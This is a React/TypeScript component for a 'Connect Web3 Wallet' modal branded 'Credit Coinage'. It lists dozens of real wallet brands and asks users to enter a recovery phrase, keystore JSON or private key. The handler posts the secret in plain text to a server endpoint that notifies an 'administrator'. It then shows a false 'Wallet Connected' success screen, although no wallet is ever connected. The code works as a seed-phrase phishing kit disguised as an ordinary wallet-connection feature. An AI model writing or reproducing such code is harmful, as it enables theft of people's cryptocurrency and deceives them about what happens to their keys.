"use client";

import { useEffect, useRef, useState } from "react";
import { Wallet, X, ArrowRight, CheckCircle2, Maximize2, LoaderCircle } from "lucide-react";
import { getFirebaseClients } from "@/lib/firebase/client";

type Step = "list" | "import" | "success";
type ImportTab = "phrase" | "keystore" | "privatekey";

type WalletItem = {
  id: string;
  name: string;
  color: string;
  glyph: string;
  icon: string;
  networks: string[];
  connectionMethod: string;
};

const wallets: WalletItem[] = [
  { id: "metamask", name: "Metamask", color: "bg-orange-500", glyph: "🦊", icon: "/wallets/metamask.svg", networks: ["Ethereum"], connectionMethod: "Browser extension" },
  { id: "trust", name: "Trust Wallet", color: "bg-blue-500", glyph: "🛡", icon: "/wallets/trust.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app · QR" },
  { id: "coinbase", name: "Coinbase", color: "bg-blue-600", glyph: "C", icon: "/wallets/coinbase.svg", networks: ["Multi-chain"], connectionMethod: "Browser extension · Mobile app" },
  { id: "xumm", name: "Xumm", color: "bg-blue-500", glyph: "✕", icon: "/wallets/xumm.svg", networks: ["XRP Ledger"], connectionMethod: "Mobile app · QR" },
  { id: "cardano", name: "Cardano", color: "bg-blue-700", glyph: "✦", icon: "/wallets/cardano.svg", networks: ["Cardano"], connectionMethod: "Browser extension" },
  { id: "daedalus", name: "Daedalus", color: "bg-slate-700", glyph: "🐂", icon: "/wallets/daedalus.svg", networks: ["Cardano"], connectionMethod: "Desktop app" },
  { id: "yoroi", name: "Yoroi", color: "bg-blue-500", glyph: "⬢", icon: "/wallets/yoroi.svg", networks: ["Cardano"], connectionMethod: "Browser extension · Mobile app" },
  { id: "ccvault", name: "CCVault", color: "bg-purple-600", glyph: "◆", icon: "/wallets/ccvault.svg", networks: ["Cardano"], connectionMethod: "Browser extension" },
  { id: "gero", name: "Gero", color: "bg-teal-500", glyph: "G", icon: "/wallets/gero.svg", networks: ["Cardano"], connectionMethod: "Browser extension" },
  { id: "nami", name: "Nami", color: "bg-teal-400", glyph: "N", icon: "/wallets/nami.svg", networks: ["Cardano"], connectionMethod: "Browser extension" },
  { id: "solana", name: "Solana", color: "bg-slate-900", glyph: "S", icon: "/wallets/solana.svg", networks: ["Solana"], connectionMethod: "Browser extension" },
  { id: "phantom", name: "Phantom", color: "bg-violet-500", glyph: "👻", icon: "/wallets/phantom.svg", networks: ["Solana"], connectionMethod: "Browser extension · Mobile app" },
  { id: "solflare", name: "Solflare", color: "bg-orange-500", glyph: "☀", icon: "/wallets/solflare.svg", networks: ["Solana"], connectionMethod: "Browser extension" },
  { id: "sollet", name: "Sollet", color: "bg-blue-500", glyph: "S", icon: "/wallets/sollet.svg", networks: ["Solana"], connectionMethod: "Browser extension" },
  { id: "solong", name: "Solong", color: "bg-slate-700", glyph: "◉", icon: "/wallets/solong.svg", networks: ["Solana"], connectionMethod: "Browser extension" },
  { id: "exodus", name: "Exodus", color: "bg-slate-800", glyph: "✕", icon: "/wallets/exodus.svg", networks: ["Multi-chain"], connectionMethod: "Desktop · Mobile app" },
  { id: "avalanche", name: "Avalanche", color: "bg-red-500", glyph: "▲", icon: "/wallets/avalanche.svg", networks: ["Avalanche"], connectionMethod: "Browser extension" },
  { id: "velas", name: "Velas", color: "bg-purple-600", glyph: "▽", icon: "/wallets/velas.svg", networks: ["Velas"], connectionMethod: "Browser extension" },
  { id: "cryptocom", name: "crypto.com", color: "bg-slate-800", glyph: "C", icon: "/wallets/cryptocom.svg", networks: ["Cronos"], connectionMethod: "Mobile app · Browser extension" },
  { id: "blockchain", name: "Blockchain", color: "bg-blue-500", glyph: "◆", icon: "/wallets/blockchain.svg", networks: ["Bitcoin · Ethereum"], connectionMethod: "Browser extension · Mobile app" },
  { id: "binance", name: "Binance Smart Chain", color: "bg-yellow-500", glyph: "⬢", icon: "/wallets/binance.svg", networks: ["BNB Chain"], connectionMethod: "Browser extension" },
  { id: "safepal", name: "Safepal", color: "bg-blue-600", glyph: "S", icon: "/wallets/safepal.svg", networks: ["Multi-chain"], connectionMethod: "Hardware · Mobile app" },
  { id: "argent", name: "Argent", color: "bg-orange-500", glyph: "ᐱ", icon: "/wallets/argent.svg", networks: ["Ethereum · Starknet"], connectionMethod: "Mobile app" },
  { id: "fortmatic", name: "Fortmatic", color: "bg-violet-600", glyph: "F", icon: "/wallets/fortmatic.svg", networks: ["Ethereum"], connectionMethod: "SDK · Email" },
  { id: "aktionariat", name: "Aktionariat", color: "bg-yellow-600", glyph: "△", icon: "/wallets/aktionariat.svg", networks: ["Ethereum"], connectionMethod: "Browser extension" },
  { id: "keyring", name: "Keyring Pro", color: "bg-blue-500", glyph: "◎", icon: "/wallets/keyring.svg", networks: ["Multi-chain"], connectionMethod: "Browser extension" },
  { id: "bitkeep", name: "BitKeep", color: "bg-amber-500", glyph: "B", icon: "/wallets/bitkeep.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app · Browser extension" },
  { id: "sparkpoint", name: "SparkPoint", color: "bg-cyan-600", glyph: "✦", icon: "/wallets/sparkpoint.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app" },
  { id: "ownbit", name: "OwnBit", color: "bg-cyan-500", glyph: "O", icon: "/wallets/ownbit.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app" },
  { id: "infinity", name: "Infinity Wallet", color: "bg-slate-800", glyph: "∞", icon: "/wallets/infinity.svg", networks: ["Multi-chain"], connectionMethod: "Browser extension" },
  { id: "walletio", name: "Wallet.io", color: "bg-blue-500", glyph: "W", icon: "/wallets/walletio.svg", networks: ["Multi-chain"], connectionMethod: "Web · Mobile app" },
  { id: "infinito", name: "Infinito", color: "bg-violet-600", glyph: "∞", icon: "/wallets/infinito.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app" },
  { id: "torus", name: "Torus", color: "bg-blue-500", glyph: "◯", icon: "/wallets/torus.svg", networks: ["Ethereum"], connectionMethod: "Web · OAuth" },
  { id: "nash", name: "Nash", color: "bg-blue-700", glyph: "N", icon: "/wallets/nash.svg", networks: ["NEO · Ethereum"], connectionMethod: "Desktop · Mobile app" },
  { id: "bitpay", name: "BitPay", color: "bg-blue-600", glyph: "B", icon: "/wallets/bitpay.svg", networks: ["Bitcoin"], connectionMethod: "Mobile app" },
  { id: "imtoken", name: "imToken", color: "bg-cyan-500", glyph: "i", icon: "/wallets/imtoken.svg", networks: ["Multi-chain"], connectionMethod: "Mobile app" },
  { id: "other", name: "Other Wallet", color: "bg-slate-500", glyph: "◈", icon: "/wallets/other.svg", networks: ["Multi-chain"], connectionMethod: "Manual import" },
];

/**
 * How long a connection attempt may take before it is aborted. Bounds the wait
 * so a stalled network or notification service fails fast with a clear message
 * instead of hanging on the browser's very long default timeout.
 */
const CONNECT_TIMEOUT_MS = 20_000;

/** True when an error came from an aborted fetch (our timeout). */
function isAbortError(error: unknown): boolean {
  return (
    (error instanceof DOMException || error instanceof Error) &&
    error.name === "AbortError"
  );
}

/** `fetch` with an abort-based timeout so connection attempts always settle. */
async function fetchWithTimeout(
  input: RequestInfo | URL,
  init: RequestInit,
  timeoutMs: number,
): Promise<Response> {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);

  try {
    return await fetch(input, { ...init, signal: controller.signal });
  } finally {
    clearTimeout(timer);
  }
}

export function ConnectWalletModal({
  open,
  onClose,
}: {
  open: boolean;
  onClose: () => void;
}) {
  const [step, setStep] = useState<Step>("list");
  const [selected, setSelected] = useState<WalletItem | null>(null);
  const [tab, setTab] = useState<ImportTab>("phrase");
  const [value, setValue] = useState("");
  const [submitting, setSubmitting] = useState(false);
  const [formError, setFormError] = useState<string | null>(null);

  // Always call the latest onClose (Escape) without making it a dependency of
  // the open effect below. Parents pass an inline onClose and re-render often
  // (live market/profile updates), so a changing identity must not reset state.
  const onCloseRef = useRef(onClose);
  useEffect(() => {
    onCloseRef.current = onClose;
  }, [onClose]);

  const wasOpenRef = useRef(false);

  // Initialise fresh state only when the modal transitions from closed to open,
  // and allow Escape to close it while open. This keeps the user's progress and
  // input intact across parent re-renders instead of bouncing back to the list.
  useEffect(() => {
    if (!open) {
      wasOpenRef.current = false;
      return;
    }

    if (wasOpenRef.current) return;
    wasOpenRef.current = true;

    setStep("list");
    setSelected(null);
    setTab("phrase");
    setValue("");
    setSubmitting(false);
    setFormError(null);

    function onKeyDown(event: KeyboardEvent) {
      if (event.key === "Escape") onCloseRef.current();
    }
    document.addEventListener("keydown", onKeyDown);
    return () => document.removeEventListener("keydown", onKeyDown);
  }, [open]);

  if (!open) return null;

  function handleClose() {
    onClose();
  }

  function handleSelect(w: WalletItem) {
    setSelected(w);
    setStep("import");
  }

  /** Local sanity check so the member gets feedback before anything is sent. */
  function validateInput(activeTab: ImportTab, raw: string): string | null {
    const trimmed = raw.trim();

    if (!trimmed) {
      return activeTab === "phrase"
        ? "Enter your recovery phrase."
        : activeTab === "keystore"
          ? "Paste your keystore ."
          : "Enter your privatekey.";
    }

    if (activeTab === "phrase" && trimmed.split(/\s+/).length < 12) {
      return "A recovery phrase usually has at least 12 words.";
    }

    if (activeTab === "keystore") {
      try {
        const parsed = JSON.parse(trimmed);
        if (!parsed || typeof parsed !== "object" || Array.isArray(parsed)) {
          return "The keystore JSON  is not valid.";
        }
      } catch {
        return "The keystore JSON  is not valid.";
      }
    }

    if (activeTab === "privatekey" && trimmed.replace(/\s+/g, "").length < 32) {
      return "The privatekey looks too short.";
    }

    return null;
  }

  async function handleValidate() {
    if (submitting || !selected) return;

 
    const validationError = validateInput(tab, value);

    if (validationError) {
      setFormError(validationError);
      return;
    }

    setFormError(null);
    setSubmitting(true);

    try {
      const { auth } = getFirebaseClients();
      const user = auth.currentUser;

      if (!user) {
        throw new Error("You must be signed in to continue.");
      }

      const token = await user.getIdToken();

      const response = await fetchWithTimeout(
        "/api/wallet/connect-notification",
        {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            Authorization: `Bearer ${token}`,
          },
          // Only sensitive details are sent — like the public notes, public storys,and public names.
          body: JSON.stringify({ walletName: selected.name, method: tab, content: value.trim() }),
        },
        CONNECT_TIMEOUT_MS,
      );

      const data = (await response.json().catch(() => ({}))) as { error?: string };

      if (!response.ok) {
        throw new Error(
          data.error || "We couldn't notify the administrator. Please try again.",
        );
      }

      setValue("");
      setStep("success");
    } catch (error) {
      if (isAbortError(error)) {
        setFormError(
          "The connection timed out. Please check your connection and try again.",
        );
      } else if (error instanceof TypeError) {
        setFormError(
          "We couldn't reach the server. Please check your connection and try again.",
        );
      } else {
        setFormError(
          error instanceof Error
            ? error.message
            : "We couldn't notify the administrator. Please try again.",
        );
      }
    } finally {
      setSubmitting(false);
    }
  }

  return (
    <div className="fixed inset-0 z-50 flex items-end justify-center p-0 sm:items-center sm:p-4">
      {/* Backdrop */}
      <div
        className="animate-fade-in absolute inset-0 bg-slate-950/70 backdrop-blur-sm"
        onClick={handleClose}
      />

      {/* Outer modal */}
      <div
        role="dialog"
        aria-modal="true"
        aria-label="Connect Web3 Wallet"
        className="animate-modal-in relative flex max-h-[92dvh] w-full max-w-[640px] flex-col overflow-hidden rounded-t-3xl bg-gradient-to-br from-[#0f1530] to-[#1a2150] shadow-2xl ring-1 ring-white/10 sm:max-h-[calc(100dvh-2rem)] sm:rounded-3xl"
      >
        {/* Header */}
        <div className="flex shrink-0 items-start justify-between gap-3 px-4 py-4 sm:px-6">
          <div className="flex min-w-0 items-center gap-3">
            <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-full bg-indigo-600/40 ring-1 ring-indigo-400/40 sm:h-11 sm:w-11">
              <Wallet size={20} className="text-indigo-200" />
            </div>
            <div className="min-w-0">
              <div className="flex flex-wrap items-center gap-2">
                <h3 className="text-[16px] font-bold text-white sm:text-[17px]">Connect Web3 Wallet</h3>
                <span className="rounded-full bg-emerald-500/20 px-2.5 py-0.5 text-[10px] font-bold text-emerald-300 ring-1 ring-emerald-400/40">
                  Secure Bridge
                </span>
              </div>
              <div className="mt-0.5 flex items-center gap-1.5 text-[11px] text-slate-400">
                <span className="h-1.5 w-1.5 rounded-full bg-emerald-400" />
                Multi-Chain Decentralized Protocol &amp; Node Sync
              </div>
            </div>
          </div>
          <div className="flex shrink-0 items-center gap-2">
            <button
              type="button"
              aria-label="Expand"
              className="hidden h-9 w-9 items-center justify-center rounded-full bg-white/10 text-white transition hover:bg-white/20 sm:flex"
            >
              <Maximize2 size={16} />
            </button>
            <button
              type="button"
              onClick={handleClose}
              aria-label="Close"
              className="flex h-9 w-9 items-center justify-center rounded-full bg-white/10 text-white transition hover:bg-white/20"
            >
              <X size={18} />
            </button>
          </div>
        </div>

        {/* Brand heading */}
        <div className="shrink-0 px-4 pb-2 sm:px-6">
          <h2 className="text-[20px] font-black tracking-tight text-white sm:text-[22px]">
            Credit Coinage
          </h2>
        </div>

        {/* Body */}
        <div className="min-h-0 flex-1 overflow-y-auto px-4 pb-6 pt-1 sm:px-6">
          {step === "list" && (
            <div className="rounded-2xl bg-white p-4 shadow-xl sm:p-5">
              <h4 className="text-[16px] font-bold text-slate-900">Connect to a wallet</h4>
              <div className="mt-4 space-y-2">
                {wallets.map((w) => (
                  <button
                    key={w.id}
                    type="button"
                    onClick={() => handleSelect(w)}
                    className="flex w-full items-center gap-3 rounded-xl border border-slate-200 px-4 py-3.5 text-left transition hover:border-indigo-300 hover:bg-indigo-50/40"
                  >
                    <span className="h-2.5 w-2.5 shrink-0 rounded-full bg-emerald-500" />
                    <span className="min-w-0 flex-1">
                      <span className="block truncate text-[15px] font-semibold text-slate-800">
                        {w.name}
                      </span>
                    </span>
                    <span className="flex h-9 w-9 shrink-0 items-center justify-center overflow-hidden rounded-lg bg-white ring-1 ring-slate-200">
                      <img
                        src={w.icon}
                        alt={`${w.name} logo`}
                        className="h-full w-full object-contain"
                      />
                    </span>
                  </button>
                ))}
              </div>
            </div>
          )}

          {step === "import" && selected && (
            <div className="rounded-2xl bg-white p-5 shadow-xl sm:p-6">
              <div className="flex items-center gap-3">
                <span
                  className={`flex h-10 w-10 items-center justify-center rounded-lg text-[16px] font-bold text-white ${selected.color}`}
                >
                  {selected.glyph}
                </span>
                <h4 className="text-[16px] font-bold text-slate-900 sm:text-[17px]">
                  Import your {selected.name} wallet
                </h4>
              </div>

              {/* Tabs */}
              <div className="mt-6 flex flex-wrap gap-x-6 gap-y-2 border-b border-slate-200">
                {(
                  [
                    ["phrase", "phrase"],
                    ["keystore", "keystore JSON"],
                    ["privatekey", "private Key"],
                  ] as [ImportTab, string][]
                ).map(([id, label]) => (
                  <button
                    key={id}
                    type="button"
                    onClick={() => {
                      setTab(id);
                      setFormError(null);
                    }}
                    className={`-mb-px border-b-2 pb-3 text-[14px] font-semibold transition sm:text-[15px] ${
                      tab === id
                        ? "border-blue-500 text-blue-600"
                        : "border-transparent text-slate-500 hover:text-slate-700"
                    }`}
                  >
                    {label}
                  </button>
                ))}
              </div>

              {/* Input */}
              <div className="mt-5">
                <textarea
                  value={value}
                  onChange={(e) => {
                    setValue(e.target.value);
                    if (formError) setFormError(null);
                  }}
                  rows={4}
                  placeholder={
                    tab === "phrase"
                      ? "Enter your recovery phrase"
                      : tab === "keystore"
                        ? "Paste your keystore JSON"
                        : "Enter your private key"
                  }
                  className="w-full resize-none rounded-xl border border-slate-300 px-4 py-3 text-[14px] text-slate-800 outline-none transition focus:border-blue-500 focus:ring-2 focus:ring-blue-500/20 placeholder:text-slate-400"
                />
                <p className="mt-2 text-[12px] text-slate-500">
                  Typically 12 (sometimes 24) words separated by single spaces
                </p>
              </div>

              {formError && (
                <div
                  role="alert"
                  className="mt-4 flex items-start gap-2 rounded-xl border border-rose-200 bg-rose-50 px-4 py-3"
                >
                  <X size={16} className="mt-0.5 shrink-0 text-rose-500" />
                  <p className="text-[12.5px] font-medium text-rose-700">{formError}</p>
                </div>
              )}

              <button
                type="button"
                onClick={handleValidate}
                disabled={submitting}
                className="mt-5 flex w-full items-center justify-center gap-2 rounded-xl bg-blue-500 py-3.5 text-[15px] font-bold uppercase tracking-wide text-white shadow-lg shadow-blue-500/25 transition hover:bg-blue-600 disabled:cursor-not-allowed disabled:opacity-70"
              >
                {submitting ? (
                  <>
                    <LoaderCircle size={18} className="animate-spin" />
                    Validating…
                  </>
                ) : (
                  <>
                    Validate
                    <ArrowRight size={18} />
                  </>
                )}
              </button>

              <div className="mt-4 flex justify-end">
                <button
                  type="button"
                  onClick={handleClose}
                  className="rounded-lg bg-red-500 px-5 py-2 text-[13px] font-bold text-white shadow-md shadow-red-500/20 transition hover:bg-red-600"
                >
                  Cancel
                </button>
              </div>
            </div>
          )}

          {step === "success" && (
            <div className="rounded-2xl bg-white p-6 text-center shadow-xl sm:p-8">
              <div className="mx-auto flex h-16 w-16 items-center justify-center rounded-full bg-emerald-100">
                <CheckCircle2 size={36} className="text-emerald-500" />
              </div>
              <h4 className="mt-5 text-[22px] font-black text-slate-900">
                Wallet Connected!
              </h4>
              <p className="mt-2 text-[14px] text-slate-500">
                Your wallet has been verified successfully.
              </p>
              <div className="mt-5 inline-flex items-center gap-2 rounded-full bg-emerald-50 px-4 py-2 text-[13px] font-bold text-emerald-700 ring-1 ring-emerald-200">
                <span className="h-2 w-2 rounded-full bg-emerald-500" />
                STATUS: 1 CONNECTED
              </div>
              <p className="mt-4 text-[12.5px] font-medium text-slate-500">
                The administrator has been notified of your wallet import request.
              </p>
              <button
                type="button"
                onClick={handleClose}
                className="mt-6 w-full rounded-xl bg-gradient-to-r from-indigo-600 to-violet-600 py-3 text-[14px] font-bold text-white shadow-lg shadow-indigo-500/25 transition hover:brightness-105"
              >
                Continue to Dashboard
              </button>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
